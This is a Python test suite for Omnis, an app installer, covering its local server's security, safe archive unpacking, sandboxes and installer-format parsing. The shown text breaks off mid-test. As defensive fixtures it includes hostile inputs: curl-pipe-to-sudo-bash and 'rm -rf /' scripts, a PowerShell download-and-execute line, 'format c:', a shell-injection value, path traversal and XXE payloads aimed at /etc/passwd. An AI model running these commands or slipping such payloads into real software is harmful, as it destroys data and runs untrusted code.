#!/usr/bin/env python3
"""Omnis tests: security, safe unpacking, file formats, core, store.

    python3 tests/test_omnis.py              # offline, a few seconds, touches nothing of yours
    OMNIS_NET=1 python3 tests/test_omnis.py  # also the tests that need the internet
    python3 tests/test_omnis.py -k Seguridad # one group

Everything is written to a throw-away folder (in RAM when /dev/shm exists): no file of the
user, no menu entry and no package is ever touched. Nothing downloaded is ever executed.
"""
import atexit
import http.client
import contextlib
import glob
import io
import json
import os
import re
import shutil
import stat
import struct
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
import unittest
import unittest.mock
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
RAM = [d for d in ("/dev/shm", os.environ.get("XDG_RUNTIME_DIR") or "") if os.path.isdir(d) and not os.statvfs(d).f_flag & os.ST_NOEXEC]
TMP = Path(tempfile.mkdtemp(prefix="omnis-test-", dir=(RAM or [None])[0]))   # in RAM, where the fake programs of the tests can run
atexit.register(shutil.rmtree, TMP, True)   # also when this file is only imported
for k, sub in (("OMNIS_HOME", "home"), ("OMNIS_CACHE", "cache"), ("OMNIS_MENU", "menu"), ("OMNIS_BIN", "bin"), ("XDG_RUNTIME_DIR", "run")):
    os.environ[k] = str(TMP / sub)
os.environ["OMNIS_IDLE"] = "0"
sys.dont_write_bytecode = True
sys.path.insert(0, str(ROOT / "backend"))

import android    # noqa: E402
import core       # noqa: E402
import formats    # noqa: E402
import inspector  # noqa: E402
import links      # noqa: E402
import linux      # noqa: E402
import server     # noqa: E402
import store      # noqa: E402
import system     # noqa: E402
import uninstaller  # noqa: E402

NET = os.environ.get("OMNIS_NET") == "1"


class Ctx:
    """Stand-in for a running job."""
    def __init__(self):
        self.lines, self.data, self.result, self.terminal = [], {}, None, False

    def log(self, s):
        self.lines.append(s)

    def check(self):
        pass

    def progress(self, *a):
        pass


def tar_bytes(members):
    """members: list of (TarInfo kwargs, data or None)."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as t:
        for kw, data in members:
            ti = tarfile.TarInfo(kw.pop("name"))
            for k, v in kw.items():
                setattr(ti, k, v)
            if data is not None:
                ti.size = len(data)
            t.addfile(ti, io.BytesIO(data) if data is not None else None)
    buf.seek(0)
    return buf


# --------------------------------------------------------------------------- security of the local server
class TestSeguridad(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = server.make_server(0)
        cls.port = cls.srv.server_port
        server.write_run(cls.port)
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()
        cls.srv.server_close()

    def req(self, method, path, body=None, headers=None, token=True):
        c = http.client.HTTPConnection("127.0.0.1", self.port, timeout=20)
        h = {"Host": f"127.0.0.1:{self.port}"}
        if token:
            h["X-Omnis-Token"] = server.TOKEN
        if body is not None and not isinstance(body, bytes):
            body = json.dumps(body).encode()
            h["Content-Type"] = "application/json"
        h.update(headers or {})
        c.request(method, path, body=body, headers=h)
        r = c.getresponse()
        data = r.read()
        c.close()
        try:
            data = json.loads(data)
        except ValueError:
            pass
        return r.status, data, r

    def test_sin_token_401(self):
        self.assertEqual(self.req("GET", "/api/info", token=False)[0], 401)

    def test_token_falso_401(self):
        self.assertEqual(self.req("GET", "/api/info", token=False, headers={"X-Omnis-Token": "x" * 43})[0], 401)

    def test_host_ajeno_403(self):   # DNS rebinding
        self.assertEqual(self.req("GET", "/api/info", headers={"Host": "evil.example"})[0], 403)
        self.assertEqual(self.req("GET", "/", token=False, headers={"Host": "evil.example"})[0], 403)

    def test_origin_ajeno_403(self):
        self.assertEqual(self.req("POST", "/api/ticket", {}, headers={"Origin": "https://evil.example"})[0], 403)

    def test_cross_site_403(self):
        self.assertEqual(self.req("GET", "/api/info", headers={"Sec-Fetch-Site": "cross-site"})[0], 403)

    def test_no_hay_api_exec(self):
        for p in ("/api/exec", "/api/run", "/api/shell"):
            self.assertEqual(self.req("POST", p, {"cmd": "id"})[0], 404, p)

    def test_ticket_un_solo_uso(self):
        s, d, _ = self.req("POST", "/api/ticket", {})
        self.assertEqual(s, 200)
        ok = self.req("POST", "/api/hello", {}, headers={"X-Omnis-Ticket": d["ticket"]}, token=False)
        self.assertEqual(ok[0], 200)
        self.assertEqual(ok[1]["token"], server.TOKEN)
        self.assertEqual(self.req("POST", "/api/hello", {}, headers={"X-Omnis-Ticket": d["ticket"]}, token=False)[0], 401)
        self.assertEqual(self.req("POST", "/api/hello", {}, headers={"X-Omnis-Ticket": "inventado"}, token=False)[0], 401)

    def test_ticket_pide_token(self):
        self.assertEqual(self.req("POST", "/api/ticket", {}, token=False)[0], 401)

    def test_cabeceras(self):
        s, _d, r = self.req("GET", "/", token=False)
        self.assertEqual(s, 200)
        csp = r.getheader("Content-Security-Policy")
        self.assertIn("script-src 'self'", csp)
        self.assertNotIn("unsafe-eval", csp)
        self.assertEqual(r.getheader("X-Frame-Options"), "DENY")
        self.assertEqual(r.getheader("X-Content-Type-Options"), "nosniff")
        self.assertIsNone(r.getheader("Access-Control-Allow-Origin"))

    def test_no_sale_de_ui(self):
        for p in ("/../backend/core.py", "/%2e%2e/backend/core.py", "/..%2fbackend/core.py", "//etc/passwd", "/../../../../etc/passwd"):
            self.assertIn(self.req("GET", p, token=False)[0], (403, 404), p)

    def test_ficheros_de_arranque_privados(self):
        run = server.RUN
        self.assertEqual(stat.S_IMODE(run.stat().st_mode), 0o700)
        self.assertEqual(stat.S_IMODE((run / "server.json").stat().st_mode), 0o600)

    def test_subida_con_nombre_peligroso(self):
        s, d, _ = self.req("PUT", "/api/upload?name=../../.bashrc", b"hola", headers={"Content-Type": "application/octet-stream"})
        self.assertEqual(s, 200, d)
        files = list((core.CACHE / "uploads").rglob("*"))
        self.assertTrue(all(core.CACHE / "uploads" in f.parents for f in files))
        self.assertFalse((TMP / ".bashrc").exists())

    def test_ficha_inexistente(self):
        self.assertIn(self.req("GET", "/api/subject/0123456789abcdef")[0], (400, 404))
        s, d, _ = self.req("POST", "/api/install", {"subject": "0123456789abcdef", "route": "x"})
        self.assertIn(s, (400, 404))

    def test_quitar_solo_nombres_validos(self):
        for old in ("/api/remove", "/api/apps/remove"):   # the old ways without preview are gone
            self.assertEqual(self.req("POST", old, {"kind": "native", "pkg": "vlc"})[0], 404)
        s, d, _ = self.req("POST", "/api/uninstall/preview", {"id": "pkg:a;rm -rf ~"})
        self.assertEqual(s, 400)
        s, d, _ = self.req("POST", "/api/uninstall/run", {"token": "0" * 24, "leftovers": ["/etc", "../.."]})
        self.assertEqual(s, 400)
        self.assertEqual(self.req("GET", "/api/inventory", token=False)[0], 401)

    def test_cuerpo_gigante(self):
        s, _d, _ = self.req("POST", "/api/refs", b"{" + b" " * 1_100_000 + b"}", headers={"Content-Type": "application/json"})
        self.assertEqual(s, 400)

    def test_ajustes_de_donaciones(self):
        d = self.req("GET", "/api/info")[1]
        self.assertIn("donate", d)
        self.assertFalse(d["donate_hidden"])
        for bad in ({"donate_hidden": "sí"}, {"theme": "x"}, [True]):
            self.assertEqual(self.req("POST", "/api/settings", bad)[0], 400)
        self.assertEqual(self.req("POST", "/api/settings", {"donate_hidden": True}, token=False)[0], 401)
        self.assertEqual(self.req("POST", "/api/settings", {"donate_hidden": True})[0], 200)
        self.assertTrue(self.req("GET", "/api/info")[1]["donate_hidden"])
        old = core.DONATE_URL
        try:
            core.DONATE_URL = "http://example.com/donar"    # only https pages
            self.assertEqual(self.req("GET", "/api/info")[1]["donate"], "")
            core.DONATE_URL = "https://example.com/donar"
            self.assertEqual(self.req("GET", "/api/info")[1]["donate"], "https://example.com/donar")
        finally:
            core.DONATE_URL = old
            core.settings(donate_hidden=False)

    def test_longitud_falsa(self):
        for n in ("-1", "abc"):
            self.assertEqual(self.req("POST", "/api/settings", b"{}", {"Content-Length": n})[0], 400)

    def test_info(self):
        s, d, _ = self.req("GET", "/api/info")
        self.assertEqual(s, 200)
        for k in ("distro", "arch", "manager", "session"):
            self.assertIn(k, d)


# --------------------------------------------------------------------------- unpacking never escapes its folder
class TestExtraccion(unittest.TestCase):
    def setUp(self):
        self.dest = Path(tempfile.mkdtemp(dir=TMP))

    def test_tar_normal(self):
        formats.extract_tar(tar_bytes([({"name": "app/bin/hola", "mode": 0o755}, b"#!/bin/sh\n")]), self.dest)
        f = self.dest / "app/bin/hola"
        self.assertTrue(f.is_file())

    def test_tar_slip(self):
        for bad in ("../fuera", "a/../../fuera", "../../../../tmp/fuera"):
            with self.assertRaises(core.OmnisError, msg=bad):
                formats.extract_tar(tar_bytes([({"name": bad}, b"x")]), self.dest)
        self.assertFalse((self.dest.parent / "fuera").exists())
        formats.extract_tar(tar_bytes([({"name": "/etc/omnis-test"}, b"x")]), self.dest)   # absolute: kept inside, like GNU tar
        self.assertTrue((self.dest / "etc/omnis-test").exists())
        self.assertFalse(Path("/etc/omnis-test").exists())

    def test_tar_enlace_fuera(self):
        with self.assertRaises(core.OmnisError):
            formats.extract_tar(tar_bytes([({"name": "x", "type": tarfile.SYMTYPE, "linkname": "/etc/passwd"}, None)]), self.dest)
        with self.assertRaises(core.OmnisError):
            formats.extract_tar(tar_bytes([({"name": "x", "type": tarfile.SYMTYPE, "linkname": "../../.."}, None)]), self.dest)

    def test_tar_escribir_a_traves_de_enlace(self):
        """A link to an inside folder is fine; a file through a link that leaves is not."""
        evil = tar_bytes([({"name": "d", "type": tarfile.SYMTYPE, "linkname": "."}, None), ({"name": "d/ok"}, b"1")])
        formats.extract_tar(evil, self.dest)
        self.assertTrue((self.dest / "ok").exists())

    def test_tar_enlaces_de_sistema_reenraizados(self):
        formats.extract_tar(tar_bytes([({"name": "usr/lib/a.so"}, b"x"), ({"name": "usr/lib/b.so", "type": tarfile.SYMTYPE, "linkname": "/usr/lib/a.so"}, None)]),
                            self.dest, root_links=True)
        link = self.dest / "usr/lib/b.so"
        self.assertTrue(link.is_symlink())
        self.assertFalse(os.readlink(link).startswith("/"))
        self.assertEqual(link.read_bytes(), b"x")

    def test_tar_sin_setuid(self):
        formats.extract_tar(tar_bytes([({"name": "su", "mode": 0o4755}, b"x")]), self.dest)
        self.assertFalse((self.dest / "su").stat().st_mode & (stat.S_ISUID | stat.S_ISGID))

    def test_zip_slip(self):
        z = self.dest.parent / "evil.zip"
        with zipfile.ZipFile(z, "w") as w:
            w.writestr("../fuera.txt", "x")
        with self.assertRaises(core.OmnisError):
            formats.extract_zip(z, self.dest)

    def test_7zip_encerrado(self):
        """7-Zip reads untrusted discs: in its jail it can write only to its destination, and has no network."""
        import subprocess
        dest = TMP / "jail-dest"
        dest.mkdir(exist_ok=True)
        argv = formats.jail(["sh", "-c", f"echo x > {TMP}/escapado.txt; echo y > {dest}/dentro.txt"], [dest])
        if argv[0] == "sh":
            self.skipTest("bubblewrap is not usable here")
        subprocess.run(argv, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=20)
        self.assertFalse((TMP / "escapado.txt").exists())
        self.assertTrue((dest / "dentro.txt").exists())
        net = subprocess.run(formats.jail(["cat", "/proc/net/dev"]), stdout=subprocess.PIPE, timeout=20).stdout.decode()
        self.assertEqual([ln.split(":")[0].strip() for ln in net.splitlines()[2:]], ["lo"])

    def test_zip_barras_de_windows(self):
        z = self.dest.parent / "win.zip"
        with zipfile.ZipFile(z, "w") as w:
            w.writestr("..\\..\\fuera.txt", "x")
        with self.assertRaises(core.OmnisError):
            formats.extract_zip(z, self.dest)


# --------------------------------------------------------------------------- reading installers without running them
def make_deb(path, control):
    def tgz(name, data):
        b = io.BytesIO()
        with tarfile.open(fileobj=b, mode="w:gz") as t:
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            t.addfile(ti, io.BytesIO(data))
        return b.getvalue()
    members = [("debian-binary", b"2.0\n"), ("control.tar.gz", tgz("./control", control.encode())), ("data.tar.gz", tgz("./usr/bin/hola", b"#!/bin/sh\n"))]
    with open(path, "wb") as f:
        f.write(b"!<arch>\n")
        for name, data in members:
            f.write(f"{name:<16}{0:<12}{0:<6}{0:<6}{100644:<8}{len(data):<10}`\n".encode())
            f.write(data + (b"\n" if len(data) % 2 else b""))


def make_pe(path, machine=0x8664, gui=True):
    dos = b"MZ" + b"\0" * 58 + struct.pack("<I", 64)
    opt = bytearray(240)
    opt[0:2] = b"\x0b\x02"
    opt[68:70] = struct.pack("<H", 2 if gui else 3)
    coff = struct.pack("<HHIIIHH", machine, 0, 0, 0, 0, len(opt), 0x22)
    Path(path).write_bytes(dos + b"PE\0\0" + coff + bytes(opt))


class TestFormatos(unittest.TestCase):
    def test_deb(self):
        p = TMP / "hola_1.0_amd64.deb"
        make_deb(p, "Package: hola\nVersion: 1.0-2\nArchitecture: amd64\nDescription: Saluda\n Larga.\n")
        c = formats.deb_control(p)
        self.assertEqual((c["Package"], c["Version"], c["Architecture"]), ("hola", "1.0-2", "amd64"))
        self.assertIn("/usr/bin/hola", formats.deb_list(p))
        card = inspector.inspect(str(p))
        self.assertEqual((card["kind"], card["family"], card["name"], card["version"]), ("deb", "linux", "hola", "1.0-2"))
        self.assertEqual(len(card["sha256"]), 64)

    def test_instalador_icarus(self):
        p = TMP / "ccsetup_online_setup.exe"      # CCleaner, Avast, AVG: Gen Digital's installer, silent with /silent
        make_pe(p)
        with open(p, "ab") as f:
            f.write(b"\0" * 64 + "ICARUS_IS_SILENT".encode("utf-16-le") + b"sfx-info/params/silent")
        self.assertEqual(formats.pe_info(p)["installer"], "icarus")
        import windows
        self.assertEqual(windows.SILENT["icarus"], ["/silent"])
        card = inspector.inspect(str(p))
        self.assertTrue(any("Gen Digital" in w["es"] for w in card["warnings"]))
        wine = next(r for r in windows.routes(card) if r.id == "wine")
        self.assertEqual(wine.level, "experimental")             # measured: it ends with 44003 on Wine

    def test_trabajo_fallido_no_deja_nada(self):
        (core.APPS / "previa").mkdir(parents=True, exist_ok=True)
        saved, undone = core.Registry.all(), []

        def step(ctx):
            for d in ("nueva", "registrada"):
                (core.APPS / d).mkdir(parents=True, exist_ok=True)
            core.ICONS.mkdir(parents=True, exist_ok=True)
            (core.ICONS / "nueva.png").write_bytes(b"x")
            core.MENU.mkdir(parents=True, exist_ok=True)
            (core.MENU / "omnis-nueva.desktop").write_text("[Desktop Entry]")
            (core.MENU / "de-otro.desktop").write_text("[Desktop Entry]")   # not Omnis': never touched
            core.Registry.put("otra", name="Otra", kind="appimage", paths=[str(core.APPS / "registrada")])
            ctx.undo.append(lambda: undone.append(1))
            raise core.OmnisError("falla", "fails")
        try:
            self.assertFalse(core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=step)]).execute())
            self.assertEqual(undone, [1])
            self.assertFalse((core.APPS / "nueva").exists())
            self.assertFalse((core.ICONS / "nueva.png").exists())
            self.assertFalse((core.MENU / "omnis-nueva.desktop").exists())
            self.assertTrue((core.MENU / "de-otro.desktop").exists())
            self.assertTrue((core.APPS / "previa").exists())           # it was there before the job
            self.assertTrue((core.APPS / "registrada").exists())       # an installed app uses it
        finally:
            core.Registry._save(saved)
            for x in (core.APPS / "previa", core.APPS / "registrada"):
                shutil.rmtree(x, ignore_errors=True)
            (core.MENU / "de-otro.desktop").unlink(missing_ok=True)

    def test_cache_de_winetricks_privada(self):
        import windows
        script = core.DATA / "engines" / "winetricks"
        script.parent.mkdir(parents=True, exist_ok=True)
        script.write_text("#!/bin/sh\n")
        seen = {}

        class C(Ctx):
            def run(self, argv, env=None, *a, **k):
                seen.update(env or {})
        try:
            windows.components_install(C(), "/usr/bin/wine", TMP / "pfx", ["corefonts"])
        finally:
            script.unlink()
        self.assertTrue(seen["W_CACHE"].startswith(str(core.WORK)))   # not ~/.cache/winetricks (135 MB stayed there)

    @unittest.skipUnless(shutil.which("gpg"), "gpg")
    def test_firma_de_fdroid(self):
        home = TMP / "gpg"
        shutil.rmtree(home, ignore_errors=True)
        home.mkdir(mode=0o700)
        g = lambda *a: subprocess.run(["gpg", "--batch", "--homedir", str(home), "--pinentry-mode", "loopback", "--passphrase", "", *a], capture_output=True)
        g("--quick-gen-key", "Prueba <p@example.invalid>", "ed25519", "sign", "never")
        fpr = re.search(r"^fpr:+([0-9A-F]{40}):", g("--with-colons", "--list-keys").stdout.decode(), re.M)[1]
        key, apk = g("--armor", "--export", fpr).stdout, TMP / "a.apk"
        apk.write_bytes(b"PK original")
        asc = g("--armor", "--detach-sign", "--output", "-", str(apk)).stdout
        saved = store.fetch, store.FDROID_KEY
        store.fetch, store.FDROID_KEY = (lambda url, **k: key), fpr
        try:
            store.fdroid_verify(Ctx(), apk, asc)
            apk.write_bytes(b"PK changed")
            self.assertRaises(core.OmnisError, store.fdroid_verify, Ctx(), apk, asc)   # a changed app is not installed
            apk.write_bytes(b"PK original")
            store.FDROID_KEY = "0" * 40
            self.assertRaises(core.OmnisError, store.fdroid_verify, Ctx(), apk, asc)   # signed, but not by F-Droid
        finally:
            store.fetch, store.FDROID_KEY = saved
            subprocess.run(["gpgconf", "--homedir", str(home), "--kill", "all"], capture_output=True)
            shutil.rmtree(home, ignore_errors=True)

    @unittest.skipUnless(shutil.which("bwrap"), "bwrap")
    def test_caja_de_arena_de_windows(self):
        import windows
        pfx = TMP / "pfx-caja"
        pfx.mkdir(exist_ok=True)
        jail = windows.sandbox(pfx, "/usr/bin/wine")
        if not jail:
            self.skipTest("bwrap no funciona en este sistema")
        secret = core.HOME / ".ssh"
        out = subprocess.run([*jail, "sh", "-c", f"ls {secret} >/dev/null 2>&1 && echo ve-ssh; ls {pfx} >/dev/null && echo ve-su-windows; touch /usr/omnis 2>/dev/null || echo solo-lectura"],
                             capture_output=True, text=True).stdout
        self.assertNotIn("ve-ssh", out)
        self.assertIn("ve-su-windows", out)
        self.assertIn("solo-lectura", out)
        # the launcher in its Windows: the opened file is the only extra thing the program sees
        saved = windows.sandbox
        windows.sandbox = lambda *a, **k: ["/bin/echo", "caja", "--"]
        try:
            run = windows.launcher(pfx, "/usr/bin/wine", "App", ["wine", "app.exe"])
        finally:
            windows.sandbox = saved
        doc = TMP / "carta.txt"
        doc.write_text("x")
        out = subprocess.run([*run, str(doc)], capture_output=True, text=True).stdout.split()
        nvidia = [x for d in sorted(glob.glob("/dev/nvidia*")) for x in ("--dev-bind", d, d)]   # without them, no OpenGL: Word closed
        self.assertEqual(out, ["caja", "--bind", str(doc), str(doc), *nvidia, "--", "wine", "app.exe", str(doc)])
        self.assertTrue(run[0].startswith(str(pfx)))                    # it goes away with the app

    @unittest.skipUnless(shutil.which("bwrap"), "bwrap")
    def test_compilar_aislado(self):
        src, dest = TMP / "codigo", TMP / "destino"
        for d in (src, dest):
            d.mkdir(exist_ok=True)
        probe = (f"[ -e {core.HOME}/.bashrc ] && echo ve-home; echo x > {src}/a && echo escribe-codigo; echo x > {dest}/b && echo escribe-destino; "
                 "touch /usr/omnis 2>/dev/null && echo escribe-sistema; python3 -c \"import socket; socket.create_connection(('1.1.1.1', 53), 3)\" 2>/dev/null && echo red")
        jail = linux.build_jail(src, dest, net=False)
        if not jail:
            self.skipTest("bwrap no funciona en este sistema")
        out = subprocess.run([*jail, "sh", "-c", probe], capture_output=True, text=True).stdout.split()
        self.assertEqual(out, ["escribe-codigo", "escribe-destino"])      # no home, no system, no network
        self.assertIn("--unshare-net", jail)
        self.assertNotIn("--unshare-net", linux.build_jail(src, dest, net=True))   # cargo, npm… download their dependencies

    def test_instalador_colgado_con_el_programa_ya_puesto(self):
        import windows
        pfx = TMP / "pfx-colgado"
        exe = pfx / "drive_c/Program Files/App/app.exe"
        pfx.mkdir(exist_ok=True)   # make_prefix made it before
        script = f"mkdir -p '{exe.parent}' && printf MZ > '{exe}' && exec sleep 600"   # like Office: installed, then hangs at 94 %
        saved, t0 = windows.STUCK, time.time()
        windows.STUCK = (1, 0.5)
        try:
            windows.run_setup(Ctx(), ["/bin/sh", "-c", script], {"WINE": "/bin/sh", "WINESERVER": "/bin/true"}, pfx, set(), False)
        finally:
            windows.STUCK = saved
        self.assertLess(time.time() - t0, 60)          # it did not wait for the 600 s
        self.assertTrue(exe.exists())

    def test_receta_de_office_desactiva_sppc(self):
        import windows
        runs = []

        class C(Ctx):
            def run(self, argv, env=None, *a, **k):
                runs.append([str(x) for x in argv])
        saved = windows.make_prefix, windows.components_install, windows.office_engine, windows.free_gb
        windows.make_prefix = windows.components_install = lambda *a, **k: None
        windows.office_engine, windows.free_gb = (lambda: "/usr/bin/wine"), (lambda *a: 100)
        try:
            prepare = next(s for s in windows.office_steps() if s.fn and "Windows" in s.title["en"])
            prepare.fn(C())
        finally:
            windows.make_prefix, windows.components_install, windows.office_engine, windows.free_gb = saved
        self.assertIn(["/usr/bin/wine", "reg", "add", r"HKCU\Software\Wine\DllOverrides", "/v", "sppc", "/t", "REG_SZ", "/d", "", "/f"], runs)   # else Office hangs at 94 %

    def test_programa_de_dos(self):
        import windows
        src = TMP / "Mi Juego Largo.com"
        src.write_bytes(bytes([0xB4, 0x4C, 0xCD, 0x21]))
        saved = windows.which, windows.out
        windows.which, windows.out = (lambda *a: "/usr/bin/flatpak"), (lambda *a, **k: windows.DOSBOX)   # DOSBox already there
        try:
            steps = windows.dos_steps({"name": "Mi Juego", "file": src.name, "path": str(src)})
            steps[-1].fn(Ctx())
        finally:
            windows.which, windows.out = saved
        e = core.Registry.all()["dos.mi-juego"]
        self.assertTrue((Path(e["paths"][0]) / "MIJUEGOL.COM").exists())                # 8.3, what DOS understands
        self.assertEqual(e["launch"][-6:], ["-c", f'MOUNT C "{e["paths"][0]}"', "-c", "C:", "-c", "MIJUEGOL.COM"])   # the prompt stays
        core.Registry.drop("dos.mi-juego")
        shutil.rmtree(e["paths"][0], ignore_errors=True)
        Path(e["paths"][1]).unlink(missing_ok=True)

    def test_motor_sin_uso_se_borra(self):
        import windows
        for n in ("wine-1.0", "wine-2.0"):
            (core.ENGINES / n / "bin").mkdir(parents=True, exist_ok=True)
            (core.ENGINES / n / "bin/wine").write_text("")
        saved = core.Registry.all()
        try:
            (core.ENGINES / "lunaria").mkdir(exist_ok=True)
            (core.ENGINES / "winetricks").write_text("x")
            core.Registry._save({"win.a": {"id": "win.a", "wine": str(core.ENGINES / "wine-2.0/bin/wine")},
                                 "android.b": {"id": "android.b", "launch": [str(core.ENGINES / "lunaria/lunaria"), "b.apk"]}})
            windows.drop_unused_engines(Ctx())
            self.assertFalse((core.ENGINES / "wine-1.0").exists())     # nobody uses it: 800 MB less
            self.assertFalse((core.ENGINES / "winetricks").exists())   # a tool no app mentions
            self.assertTrue((core.ENGINES / "wine-2.0").exists())      # an installed app still needs it
            self.assertTrue((core.ENGINES / "lunaria").exists())       # and this one, an Android game
            core.Registry.file().write_text("{roto", "utf-8")
            windows.drop_unused_engines(Ctx())
            self.assertTrue((core.ENGINES / "wine-2.0").exists())      # unreadable list: keep everything
        finally:
            core.Registry._save(saved)
            shutil.rmtree(core.ENGINES / "wine-1.0", ignore_errors=True)
            shutil.rmtree(core.ENGINES / "wine-2.0", ignore_errors=True)
            shutil.rmtree(core.ENGINES / "lunaria", ignore_errors=True)

    def test_instalador_en_disco_ntfs(self):
        import windows
        self.assertIn(windows.fs_type(str(TMP)), ("tmpfs", "ext4", "btrfs", "xfs", "overlay", "zfs", "f2fs"))
        f = TMP / "programa.exe"
        f.write_bytes(b"MZ" + b"\0" * 100)
        self.assertEqual(windows.runnable(Ctx(), str(f)), str(f))  # on a Linux drive it runs where it is
        saved = windows.fs_type
        windows.fs_type = lambda path: "ntfs3"                     # Wine cannot map programs from there (c0000017)
        try:
            copy = windows.runnable(Ctx(), str(f))
        finally:
            windows.fs_type = saved
        self.assertTrue(copy.startswith(str(core.WORK)))
        self.assertEqual(Path(copy).read_bytes(), f.read_bytes())

    def test_pe(self):
        p = TMP / "setup.exe"
        make_pe(p)
        i = formats.pe_info(p)
        self.assertEqual(i["arch"], "x86_64")
        self.assertTrue(i["gui"])
        self.assertEqual(inspector.inspect(str(p))["family"], "windows")

    def test_elf_needed_sin_ejecutar(self):
        ls = "/bin/ls" if os.path.exists("/bin/ls") else sys.executable
        info = formats.elf_needed(ls)
        if info is None:
            self.skipTest("no ELF here")
        self.assertTrue(any(n.startswith("libc") for n in info["needed"]) or not info["needed"])
        self.assertIsNone(formats.elf_needed(__file__))

    def test_script_peligroso(self):
        p = TMP / "instala.sh"
        p.write_text("#!/bin/sh\ncurl -fsSL https://example.com/x | sudo bash\nrm -rf /\n")
        card = inspector.inspect(str(p))
        self.assertEqual(card["kind"], "script")
        self.assertTrue(card["warnings"])

    def test_detect_por_contenido(self):
        p = TMP / "foto.deb"          # the name lies: the bytes decide
        p.write_bytes(b"\x89PNG\r\n\x1a\n" + b"\0" * 64)
        self.assertNotEqual(inspector.detect(str(p)), "deb")


# --------------------------------------------------------------------------- every format of every system
def make_zip(path, files, stored=False):
    with zipfile.ZipFile(path, "w", zipfile.ZIP_STORED if stored else zipfile.ZIP_DEFLATED) as z:
        for n, d in files.items():
            z.writestr(n, d)
    return path


MANIFEST = """<?xml version="1.0"?><!DOCTYPE p [<!ENTITY e SYSTEM "file:///etc/passwd">]>
<Package><Identity Name="Acme.Notas" Version="1.2.3.0" ProcessorArchitecture="x64" Publisher="CN=Acme"/>
<Properties><DisplayName>Notas</DisplayName><PublisherDisplayName>Acme &e;</PublisherDisplayName></Properties>
<Applications><Application Id="App" Executable="Notas\\notas.exe" EntryPoint="Windows.FullTrustApplication"/></Applications></Package>"""


def fake_iso(path, label):
    """Just enough of an ISO 9660 disc: the volume descriptor with its name."""
    data = bytearray(0x9000)
    data[0x8000:0x8006] = b"\x01CD001"
    data[0x8028:0x8048] = label.ljust(32).encode()
    Path(path).write_bytes(bytes(data))
    return path


class TestTodosLosFormatos(unittest.TestCase):
    def pe_bytes(self):
        make_pe(TMP / "pe.exe")
        return (TMP / "pe.exe").read_bytes()

    def routes(self, card):
        return [r.id for r in links.file_routes(card)]

    def test_msix(self):
        p = make_zip(TMP / "notas.msix", {"AppxManifest.xml": MANIFEST, "Notas/notas.exe": self.pe_bytes()})
        card = inspector.inspect(str(p))
        self.assertEqual((card["kind"], card["family"], card["name"], card["version"]), ("msix", "windows", "Notas", "1.2.3.0"))
        self.assertEqual(card["extra"]["exe"], "Notas\\notas.exe")
        self.assertTrue(self.routes(card))

    def test_msix_sin_entidades(self):
        m = formats.appx_manifest(MANIFEST)
        self.assertEqual(m["publisher"], "Acme &e;")     # never expanded: no file of the PC gets in
        self.assertNotIn("root:", json.dumps(m))

    def test_msix_bundle(self):
        inner = io.BytesIO()
        make_zip(inner, {"AppxManifest.xml": MANIFEST, "Notas/notas.exe": self.pe_bytes()})
        lang = io.BytesIO()
        make_zip(lang, {"AppxManifest.xml": "<Package/>"})
        p = make_zip(TMP / "notas.msixbundle", {"AppxMetadata/AppxBundleManifest.xml": "<Bundle/>", "Notas_1.2.3.0_language-es.msix": lang.getvalue(),
                                                "Notas_1.2.3.0_x64.msix": inner.getvalue(), "Notas_1.2.3.0_scale-200.msix": lang.getvalue()}, stored=True)
        self.assertEqual(inspector.detect(str(p)), "msix")
        self.assertEqual(formats.msix_info(p)["inner"], "Notas_1.2.3.0_x64.msix")
        self.assertEqual(formats.msix_pick(["A_language-es.msix", "A_x86.msix", "A_x64.msix", "A_scale-125.msix"]), "A_x64.msix")
        self.assertIsNone(formats.msix_pick(["A_language-es.msix", "A_scale-100.appx"]))

    def test_appinstaller(self):
        p = TMP / "notas.appinstaller"
        p.write_text('<?xml version="1.0"?><AppInstaller Uri="https://example.com/n.appinstaller"><MainPackage Name="Acme.Notas" '
                     'Version="1.0.0.0" Uri="https://example.com/n.msix"/></AppInstaller>')
        card = inspector.inspect(str(p))
        self.assertEqual((card["kind"], card["name"], card["extra"]["appinstaller"]), ("msix", "Notas", "https://example.com/n.msix"))
        p.write_text(p.read_text().replace("https://example.com/n.msix", "http://example.com/n.msix"))
        self.assertIsNone(inspector.inspect(str(p))["extra"]["appinstaller"])   # only https

    def test_scripts_de_windows(self):
        for name, data in (("borra.bat", b"@echo off\r\nformat c: /q\r\n"),
                           ("baja.ps1", b"\xff\xfe" + "iex (New-Object Net.WebClient).DownloadString('http://x')".encode("utf-16-le"))):
            p = TMP / name
            p.write_bytes(data)
            card = inspector.inspect(str(p))
            self.assertEqual((card["kind"], card["family"], card["trust"]["level"]), ("winscript", "windows", "danger"), name)
            self.assertTrue(self.routes(card))

    def test_parches(self):
        p = TMP / "ajustes.reg"
        p.write_text("Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\Acme]\r\n")
        card = inspector.inspect(str(p))
        self.assertEqual((card["kind"], card["extra"]["patch"]), ("winpatch", "reg"))
        self.assertTrue(self.routes(card))
        ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 600
        for name, data, kind, patch in (("arreglo.msp", ole, "winpatch", "msp"), ("kb1.msu", b"MSCF" + b"\0" * 600, "winpatch", "msu"),
                                        ("datos.cab", b"MSCF" + b"\0" * 600, "winzip", None), ("setup.msi", ole, "msi", None)):
            (TMP / name).write_bytes(data)
            card = inspector.inspect(str(TMP / name))
            self.assertEqual((card["kind"], card["extra"].get("patch")), (kind, patch), name)
            self.assertTrue(self.routes(card), name)
        self.assertEqual(self.routes(inspector.inspect(str(TMP / "kb1.msu"))), ["vm"])

    def test_dos(self):
        p = TMP / "JUEGO.EXE"
        p.write_bytes(b"MZ" + b"\x90" * 200)
        card = inspector.inspect(str(p))
        self.assertEqual((card["kind"], card["family"]), ("dos", "windows"))
        self.assertEqual(self.routes(card), ["dosbox"])

    def test_aab_y_apk_divididos(self):
        import android
        p = make_zip(TMP / "app.aab", {"BundleConfig.pb": b"\0", "base/manifest/AndroidManifest.xml": b"\0"})
